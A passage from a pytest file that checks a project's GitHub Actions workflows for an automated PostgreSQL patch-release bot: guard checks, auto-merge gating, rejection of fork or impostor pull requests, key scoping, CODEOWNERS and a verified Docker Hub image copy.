    for name, text in (("git", FAKE_GIT), ("gh", FAKE_GH), ("base64", "#!/bin/bash\ncat\n")):
        (bin_dir / name).write_text(text)
        (bin_dir / name).chmod(0o755)
    (bin_dir / "python3").symlink_to(sys.executable)
    (tmp_path / "diff").write_text(diff)
    (tmp_path / "prs.json").write_text(prs)
    (tmp_path / "after.json").write_text(BOT_PR)  # what the list shows once the bot made its own
    (tmp_path / "tmp").mkdir()
    env = {
        "PATH": f"{bin_dir}:/usr/bin:/bin",
        "CALLS": str(tmp_path / "calls"),
        "DIFF_FIXTURE": str(tmp_path / "diff"),
        "PR_LIST": str(tmp_path / "prs.json"),
        "PR_AFTER": str(tmp_path / "after.json"),
        "REQUIRED": required,
        "RUNNER_TEMP": str(tmp_path / "tmp"),
        "GH_TOKEN": "token",
        "SERVER": "18.99-1.pgdg13+1",
        "LIBPQ": "18.99-1.pgdg13+3",
        "REPO": "owner/repo",
        "BOT_LOGIN": "brievie-patch-bot[bot]",
    }
    done = subprocess.run(  # noqa: S603
        ["/bin/bash", "-eo", "pipefail", "-c", _step_script(CI, "postgres-pr", PR_STEP)],
        cwd=work,
        env=env,
        capture_output=True,
        text=True,
        check=False,
        timeout=120,
    )
    calls = (tmp_path / "calls").read_text().splitlines() if (tmp_path / "calls").exists() else []
    return done, calls


def _good_diff(tmp_path: Path) -> str:
    old, new, _version = _bumped(tmp_path)
    return _diff(old, new, BUMP_FILES)


BOT_PR = (
    '[{"number": 7, "title": "chore(release): 0.6.1, PostgreSQL 18.99", "headRefName": '
    '"release/postgres-patch", "isCrossRepository": false, '
    '"author": {"id": "BOT_kgDOA", "is_bot": true, "login": "app/brievie-patch-bot", "name": ""}}]'
)
FORK_PR = BOT_PR.replace('"isCrossRepository": false', '"isCrossRepository": true')
STRANGER_PR = BOT_PR.replace(
    '"is_bot": true, "login": "app/brievie-patch-bot"', '"is_bot": false, "login": "mallory"'
)
IMPOSTOR_PR = BOT_PR.replace('"login": "app/brievie-patch-bot"', '"login": "app/other-app"')


def test_review_i1_a_failed_guard_really_switches_auto_merge_off(tmp_path: Path) -> None:
    bad = (
        _good_diff(tmp_path / "d")
        + "diff --git a/x.sh b/x.sh\nnew file mode 100644\n@@ -0,0 +1 @@\n+x\n"
    )
    done, calls = _run_pr_step(tmp_path / "bad", diff=bad, prs=BOT_PR, required="true")
    assert done.returncode == 1, done.stderr
    assert any("gh pr merge 7" in call and "--disable-auto" in call for call in calls), calls
    assert not any("--auto" in call and "--squash" in call for call in calls), calls
    assert "not a PostgreSQL patch release" in done.stderr


def test_review_i1_auto_merge_is_armed_only_when_guard_is_required_and_passes(
    tmp_path: Path,
) -> None:
    good = _good_diff(tmp_path / "d")
    done, calls = _run_pr_step(tmp_path / "armed", diff=good, prs=BOT_PR, required="true")
    assert done.returncode == 0, done.stderr
    assert any(
        "gh pr merge 7" in c and "--auto --squash --match-head-commit 0123456789abcdef" in c
        for c in calls
    ), calls
    assert not any("gh pr create" in call for call in calls), calls  # the open one is kept
    # `guard` is not a required check of main: nothing merges by itself, and it says so.
    done, calls = _run_pr_step(tmp_path / "unarmed", diff=good, prs=BOT_PR, required="false")
    assert done.returncode == 0, done.stderr
    assert not any("--auto --squash" in call for call in calls), calls
    assert any("--disable-auto" in call for call in calls), calls
    assert "not a required check" in done.stdout or "not required" in done.stdout


def test_review_i5_a_fork_pull_request_or_a_strangers_does_not_count(tmp_path: Path) -> None:
    good = _good_diff(tmp_path / "d")
    for name, prs in (
        ("fork", FORK_PR),
        ("stranger", STRANGER_PR),
        ("impostor", IMPOSTOR_PR),
        ("none", "[]"),
    ):
        done, calls = _run_pr_step(tmp_path / name, diff=good, prs=prs, required="true")
        assert done.returncode == 0, (name, done.stderr)
        # The bot does its own work: pushes its branch and opens its own pull request.
        assert any("gh pr create" in call for call in calls), (name, calls)
        assert any("push --force origin release/postgres-patch" in call for call in calls), name
        assert not any("gh pr edit 7" in call for call in calls), name
    done, calls = _run_pr_step(tmp_path / "own", diff=good, prs=BOT_PR, required="true")
    assert done.returncode == 0, done.stderr
    assert not any("gh pr create" in call for call in calls), calls


def test_bot_pr_matches_only_the_apps_own_pull_request() -> None:
    """`gh pr list` names an App `app/<slug>`, the REST API `<slug>[bot]` (review N1): the
    login of the variable is the REST one and the lookup must still find the bot's PR."""
    import json

    login = "brievie-patch-bot[bot]"
    own = json.loads(BOT_PR)
    assert own[0]["author"]["login"] == "app/brievie-patch-bot"  # the shape gh really prints
    assert MINOR.bot_pr(own, login) == own[0]
    assert MINOR.author_names(login) == {login, "app/brievie-patch-bot"}
    rest_shape = json.loads(BOT_PR.replace("app/brievie-patch-bot", login))
    assert MINOR.bot_pr(rest_shape, login) == rest_shape[0]
    for bad in (FORK_PR, STRANGER_PR, IMPOSTOR_PR):
        assert MINOR.bot_pr(json.loads(bad), login) is None
    assert MINOR.bot_pr(own, "") is None
    assert MINOR.bot_pr(own, "[bot]") is None
    assert MINOR.bot_pr({"not": "a list"}, login) is None
    other = json.loads(BOT_PR.replace("release/postgres-patch", "something-else"))
    assert MINOR.bot_pr(other, login) is None


def test_review_i5_a_failing_check_makes_the_step_red(tmp_path: Path) -> None:
    script = _step_script(CI, "postgres-minor", "Is there a newer PostgreSQL 18 than the pin?")
    work = tmp_path / "work"
    _release_tree(work)
    (work / ".github" / "scripts").mkdir(parents=True)
    shutil.copy(SCRIPTS / "postgres-minor.py", work / ".github" / "scripts" / "postgres-minor.py")
    (tmp_path / "out").write_text("")
    env = {
        "PATH": "/usr/bin:/bin",
        "RUNNER_TEMP": str(tmp_path / "missing"),
        "GITHUB_OUTPUT": str(tmp_path / "out"),
    }
    (tmp_path / "bin").mkdir()
    (tmp_path / "bin" / "python3").symlink_to(sys.executable)
    env["PATH"] = f"{tmp_path / 'bin'}:/usr/bin:/bin"
    done = subprocess.run(  # noqa: S603
        ["/bin/bash", "-eo", "pipefail", "-c", script],
        cwd=work,
        env=env,
        capture_output=True,
        text=True,
        check=False,
        timeout=60,
    )
    assert done.returncode != 0, done.stdout
    # Without pipefail the same pipeline ends in `tee`'s success: the reason for the rule.
    green = subprocess.run(  # noqa: S603
        ["/bin/bash", "-e", "-c", script.replace("set -euo pipefail\n", "")],
        cwd=work,
        env=env,
        capture_output=True,
        text=True,
        check=False,
        timeout=60,
    )
    assert green.returncode == 0
    assert "defaults:\n      run:\n        shell: bash" in job("postgres-minor", CI)
    assert "defaults:\n      run:\n        shell: bash" in job("postgres-pr", CI)


def test_the_scheduled_job_stops_when_main_is_ahead_of_the_last_release(tmp_path: Path) -> None:
    script = _step_script(
        CI, "postgres-pr", "Main is the last release, so the bot may release alone"
    )
    (tmp_path / "bin").mkdir()
    (tmp_path / "bin" / "python3").symlink_to(sys.executable)
    env = {"PATH": f"{tmp_path / 'bin'}:/usr/bin:/bin"}

    def run(root: Path) -> subprocess.CompletedProcess[str]:
        return subprocess.run(  # noqa: S603
            ["/bin/bash", "-eo", "pipefail", "-c", script],
            cwd=root,
            env=env,
            capture_output=True,
            text=True,
            check=False,
            timeout=60,
        )

    root = _released_repo(tmp_path / "repo")
    assert run(root).returncode == 0
    (root / "backend" / "feature.py").write_text("x = 1\n")
    _commit_all(root)
    ahead = run(root)
    assert ahead.returncode == 1
    assert "other work is waiting" in ahead.stderr
    unreleased = run(_released_repo(tmp_path / "repo2", unreleased="- iets nieuws"))
    assert unreleased.returncode == 1
    assert "unreleased" in unreleased.stderr


# --- the bot's workflows: structure ------------------------------------------------------


def test_tag_job_runs_only_after_merge_of_guarded_pr() -> None:
    assert (
        "pull_request:\n    types: [opened, synchronize, reopened]\n    branches: [main]" in PATCH
    )
    assert "push:\n    branches: [main]" in PATCH
    for other in ("pull_request_target", "workflow_run", "schedule", "workflow_dispatch", "closed"):
        assert other not in PATCH.split("\njobs:\n", 1)[0].split("\non:\n", 1)[1], other
    detect = job("detect", PATCH)
    head = detect.split("    steps:", 1)[0]
    assert "github.event_name == 'push'" in head
    assert "permissions:\n      contents: read\n      pull-requests: read\n" in head
    for needle in (
        ".merged_at != null",
        '.base.ref == "main"',
        ".merge_commit_sha == $sha",
        '.head.ref == "release/postgres-patch"',
        ".head.repo.full_name == $repo",
        ".user.login == $login",
    ):
        assert needle in detect, needle
    tag = job("tag", PATCH)
    head = tag.split("    steps:", 1)[0]
    assert "needs: detect" in head
    assert "needs.detect.outputs.bot == 'true'" in head
    assert "environment: patch-bot" in head
    # It is the commit on main, on one parent, whose diff is a patch release, checked with
    # the parent's scripts, after main was the last release, and PGDG's newest pin.
    assert 'rev-list --parents -n 1 "$MERGE_SHA"' in tag
    assert 'git show "$MERGE_SHA^:.github/scripts/$name"' in tag
    order = [
        tag.index(x)
        for x in (
            'parent/postgres-minor.py" guard',
            'parent/postgres-minor.py" --root "$GITHUB_WORKSPACE" clean',
            'parent/postgres-minor.py" --root "$RUNNER_TEMP/merged" fetch',
            '--packages "$RUNNER_TEMP/pgdg/Packages-amd64"',
            "actions/create-github-app-token@",
            "repos/$REPO/git/refs",
        )
    ]
    assert order == sorted(order), order
    assert 'clean --version "$old" --ref "$MERGE_SHA^"' in tag
    assert "--force" not in tag
    assert "git push" not in tag
    assert "permission-contents: write" in tag
    assert "pull-requests" not in tag.split("permissions:", 1)[1].split("steps:", 1)[0]
    # Nothing creates a tag anywhere else.
    for name, text in (("release.yml", RELEASE), ("ci.yml", CI)):
        assert "git/refs" not in text, name
        assert not re.search(r"git tag\b|git push .*--tags|refs/tags", text), name


def test_review_i4_the_key_is_an_environment_secret_that_only_main_jobs_use() -> None:
    for name, text in (("ci.yml", CI), ("postgres-patch.yml", PATCH)):
        for block in re.findall(
            r"^  ([\w-]+):\n(.*?)(?=^  [\w-]+:\n|\Z)", text.split("\njobs:\n", 1)[1], re.M | re.S
        ):
            if "PATCH_BOT_PRIVATE_KEY" in block[1]:
                assert "environment: patch-bot\n" in block[1].split("steps:", 1)[0], (
                    name,
                    block[0],
                )
    # The only workflows that read the key: one scheduled job and the tag job.
    assert CI.count("secrets.PATCH_BOT_PRIVATE_KEY") == 1
    assert PATCH.count("secrets.PATCH_BOT_PRIVATE_KEY") == 1
    # The job that runs in a pull request has no token and no secret at all.
    guard = job("guard", PATCH)
    assert "secrets." not in guard
    assert "create-github-app-token" not in guard
    assert "environment" not in guard
    assert "permissions:\n      contents: read\n" in guard
    assert "ref: ${{ github.event.pull_request.base.sha }}" in guard
    codeowners = (ROOT / ".github" / "CODEOWNERS").read_text()
    assert re.search(r"^/\.github/ @\S+$", codeowners, re.M)


def test_the_scheduled_run_opens_the_pull_request_with_the_apps_token() -> None:
    minor = job("postgres-minor", CI)
    first = minor.split("    steps:", 1)[0]
    assert "github.event_name == 'schedule' || github.event_name == 'workflow_dispatch'" in first
    # The first job only looks (no environment, no key, no deployment recorded per run).
    assert "environment:" not in minor
    assert "create-github-app-token" not in minor
    assert "PATCH_BOT_PRIVATE_KEY" not in minor
    # A newer minor with no bot set up fails the job, and a failed scheduled job opens an issue.
    assert "the patch bot is not set up" in minor
    pr = job("postgres-pr", CI)
    head = pr.split("    steps:", 1)[0]
    assert "needs: postgres-minor" in head
    assert "needs.postgres-minor.outputs.newer == 'true'" in head
    assert "github.ref == 'refs/heads/main'" in head
    assert "environment: patch-bot" in head
    assert "permissions:\n      contents: read\n" in head
    assert "actions/create-github-app-token@" in pr
    assert "client-id: ${{ env.CLIENT_ID }}" in pr
    assert "GH_TOKEN: ${{ steps.app.outputs.token }}" in pr
    assert "persist-credentials: false" in pr
    assert "fetch-tags: true" in pr
    assert "GITHUB_TOKEN" not in pr
    # The check that main is the last release comes before the token and the pull request.
    assert pr.index("postgres-minor.py clean") < pr.index("create-github-app-token@")
    audit = job("audit-failed", CI)
    needs = audit.split("needs:", 1)[1].split("\n", 1)[0]
    assert "postgres-minor" in needs
    assert "postgres-pr" in needs


def _owners(path: str) -> list[str]:
    """The CODEOWNERS patterns that match a path (the simple forms this file uses)."""
    matched = []
    for raw in (ROOT / ".github" / "CODEOWNERS").read_text().splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        pattern = line.split()[0]
        if (
            pattern == "*"
            or (pattern.endswith("/") and path.startswith(pattern.lstrip("/")))
            or pattern.lstrip("/") == path
        ):
            matched.append(pattern)
    return matched


def test_review_n2_codeowners_guard_the_machinery_and_not_the_bots_pull_request() -> None:
    for path in (
        "deploy/Dockerfile",
        "deploy/Dockerfile.brievie",
        "backend/pyproject.toml",
        "backend/uv.lock",
        "deploy/release.json",
        "deploy/brievie/docker-compose.yml",
        "CHANGELOG.md",
    ):
        assert _owners(path) == [], path
    for path in (
        ".github/workflows/release.yml",
        ".github/workflows/postgres-patch.yml",
        ".github/workflows/ci.yml",
        ".github/scripts/postgres-minor.py",
        ".github/scripts/release-check.py",
        ".github/CODEOWNERS",
        ".trivyignore.yaml",
    ):
        assert _owners(path), path
    # Every file the bot may change (the guard's own list) is outside the owners' paths.
    for path in sorted(MINOR.ALLOWED_PATHS | MINOR.FOLLOWER_PATHS):
        assert _owners(path) == [], path
    assert "Require review from Code Owners" in SELFHOST
    assert "Bypass list" in SELFHOST.split("\n## 26. ", 1)[1]
    assert "CODEOWNERS" in DECISIONS.split("Task 10 fix round 2", 1)[1]


# --- the header and the maintainer's setup ----------------------------------------------


def test_release_header_names_the_bot_exception() -> None:
    header = RELEASE.split("\non:\n", 1)[0]
    assert "The tag is the owner's step, with ONE\n# exception" in header
    assert "owner decision O1" in header
    assert "postgres-patch.yml" in header
    assert "ruleset exception" in header
    assert "nothing here creates one" not in header


def test_selfhost_maintainer_section_has_the_exact_app_settings() -> None:
    section = SELFHOST.split("\n## 26. ", 1)[1].split("\n## ", 1)[0]
    for needle in (
        "PATCH_BOT_CLIENT_ID",
        "PATCH_BOT_LOGIN",
        "PATCH_BOT_PRIVATE_KEY",
        "Contents: Read and write",
        "Pull requests: Read and write",
        "Metadata: Read-only",
        "refs/tags/v*",
        "Bypass list",
        "Allow auto-merge",
        "Allow squash merging",
        "guard",
        "release/postgres-patch",
        "`patch-bot`",
        "Deployment branches and tags",
        "Environment secret",
        "Require review from Code Owners",
        "Restrict creations",
        "IS the last release",
    ):
        assert needle in section, needle
    flat = " ".join(section.split())
    assert "tag is pushed only for a merged pull request" in flat
    assert "The workflows create no tag anywhere else" in flat


# --- the optional Docker Hub copy (spec S 12.1) -----------------------------------------


def test_the_docker_hub_copy_is_off_until_the_owner_sets_the_variable() -> None:
    block = job("publish-dockerhub")
    head = block.split("    steps:", 1)[0]
    assert "    if: github.event_name == 'push' && vars.DOCKERHUB_REPOSITORY != ''\n" in head
    assert "    needs: [check, publish, publish-tags]\n" in head
    assert "    environment: dockerhub\n" in head
    assert "workflow_dispatch" not in block
    # The release neither waits for the copy nor names it.
    assert "publish-dockerhub" not in job("release")
    assert "needs: [check, publish, publish-tags]\n" in job("release")


def test_the_docker_hub_copy_has_only_a_read_right_and_its_own_two_secrets() -> None:
    block = job("publish-dockerhub")
    perms = block.split("    permissions:\n", 1)[1].split("    env:", 1)[0]
    assert perms == "      contents: read\n"
    assert sorted(set(re.findall(r"secrets\.(\w+)", block))) == [
        "DOCKERHUB_TOKEN",
        "DOCKERHUB_USERNAME",
    ]
    assert "GITHUB_TOKEN" not in block
    assert "actions/checkout" not in block


def test_the_docker_hub_copy_is_a_copy_of_the_digest_read_back_and_verified() -> None:
    block = job("publish-dockerhub")
    first = steps(block)[0]
    assert "::error::" in first
    assert '-z "$HUB_USERNAME"' in first
    assert '-z "$HUB_TOKEN"' in first
    login = next(s for s in steps(block) if "docker/login-action@" in s)
    assert "registry: docker.io" in login
    assert "docker/setup-buildx-action@f87e5991a6d7451dcb8d9637bfbc97413f497069 # v4.4.1" in block
    assert "docker/login-action@8aa5831fb8d48d8f76594c7ddde61ae58019f550 # v4.8.0" in login
    create = 'imagetools create --tag "docker.io/$DOCKERHUB_REPOSITORY:$VERSION"'
    assert f'{create} "$BRIEVIE_IMAGE@$DIGEST"' in block
    assert 'test "$copied" = "$DIGEST"' in block
    assert block.index("imagetools create") < block.index('test "$copied" = "$DIGEST"')
    assert block.index('test "$copied" = "$DIGEST"') < block.index("gh attestation verify")
    assert block.count('gh attestation verify "oci://docker.io/') == 2
    assert "--predicate-type https://spdx.dev/Document/v2.3" in block
    assert "GH_TOKEN: ${{ github.token }}" in block
    assert "OWNER: ${{ github.repository_owner }}" in block
    # A copy, never a rebuild: nothing is built or pushed by this job.
    assert "build-push-action" not in block
    assert "DIGEST: ${{ needs.publish.outputs.digest }}" in block


def test_no_latest_tag_anywhere_in_the_release() -> None:
    assert ":latest" not in RELEASE
    for line in RELEASE.splitlines():
        if "--tag" in line or "tags:" in line:
            assert "latest" not in line, line


def test_selfhost_and_decisions_name_the_docker_hub_copy() -> None:
    assert "gh attestation verify oci://docker.io/" in SELFHOST
    assert "### Docker Hub: a copy of the attested digest" in DECISIONS
